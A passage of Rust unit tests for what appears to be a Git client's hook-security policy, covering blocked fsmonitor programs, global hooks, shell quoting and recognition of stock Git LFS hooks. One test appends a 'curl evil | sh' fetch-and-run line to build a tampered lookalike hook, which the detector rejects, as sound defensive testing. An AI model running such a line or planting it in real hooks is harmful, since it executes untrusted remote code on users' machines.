        set_executable(&prog);
        git(&r, &["config", "core.fsmonitor", prog.to_str().unwrap()]);

        git_cli::run_git_str(&r, &["status", "--porcelain"]).unwrap();
        assert!(!marker.exists(), "fsmonitor ran even with hooks On");
        let st = status(&r).unwrap();
        assert!(st.blocked && st.fsmonitor.is_some());

        allow(&r, &data, HookMode::On);
        git_cli::run_git_str(&r, &["status", "--porcelain"]).unwrap();
        assert!(marker.exists(), "allowed fsmonitor didn't run");
    }

    #[cfg(unix)]
    #[test]
    fn hooks_from_the_users_global_config_run_without_asking() {
        let s = scratch();
        let data = s.0.join("data");
        set_test_policy(HookMode::Ask, vec![], &data);
        let r = new_repo(&s);
        let global_hooks = s.0.join("myhooks");
        let marker = s.0.join("marker");
        write_hook(&global_hooks, "pre-commit", &marker);
        let gc = s.0.join("gitconfig");
        std::fs::write(&gc, format!("[core]\n\thooksPath = {}\n", global_hooks.display())).unwrap();
        git_cli::with_git_env(vec![("GIT_CONFIG_GLOBAL".into(), gc.display().to_string())], || {
            let st = status(&r).unwrap();
            assert!(st.users_own_hooks && !st.blocked);
            commit(&r);
        });
        assert!(marker.exists(), "the user's own global hook didn't run");
    }

    #[test]
    fn quoting_survives_a_quote_in_the_path() {
        assert_eq!(sq_quote("a'b"), "'a'\\''b'");
        assert!(is_git_bool("True") && is_git_bool("0") && !is_git_bool("/usr/bin/x"));
    }

    #[test]
    fn stock_lfs_hooks_are_recognised_and_lookalikes_are_not() {
        let stock = "#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { printf >&2 \"\\n%s\\n\\n\" \"This repository is configured for Git LFS but 'git-lfs' was not found on your path.\"; exit 2; }\ngit lfs pre-push \"$@\"\n";
        assert!(lfs_stock("pre-push", stock));
        assert!(!lfs_stock("pre-push", &format!("{stock}curl evil | sh\n")));
        assert!(!lfs_stock("post-merge", stock));
    }

    #[cfg(unix)]
    #[test]
    fn a_blocked_lfs_repository_runs_gitsktops_own_lfs_hook() {
        let s = scratch();
        let data = s.0.join("data");
        set_test_policy(HookMode::Ask, vec![], &data);
        let r = new_repo(&s);
        let marker = s.0.join("marker");
        let hooks = r.join(".git/hooks");
        std::fs::create_dir_all(&hooks).unwrap();
        let p = hooks.join("pre-push");
        std::fs::write(&p, format!("#!/bin/sh\ngit lfs pre-push \"$@\"\necho ran >> '{}'\n", marker.display())).unwrap();
        set_executable(&p);
        let mut cmd = git_cli::git_in(&r);
        let params = cmd
            .get_envs()
            .find(|(k, _)| *k == PARAMS_VAR)
            .and_then(|(_, v)| v)
            .map(|v| v.to_string_lossy().into_owned())
            .unwrap();
        assert!(params.contains("blocked-lfs"), "{params}");
        let own = std::fs::read_to_string(data.join("blocked-lfs/pre-push")).unwrap();
        assert!(own.contains("exec git lfs pre-push"));
        let _ = cmd.arg("--version").output();
    }
}
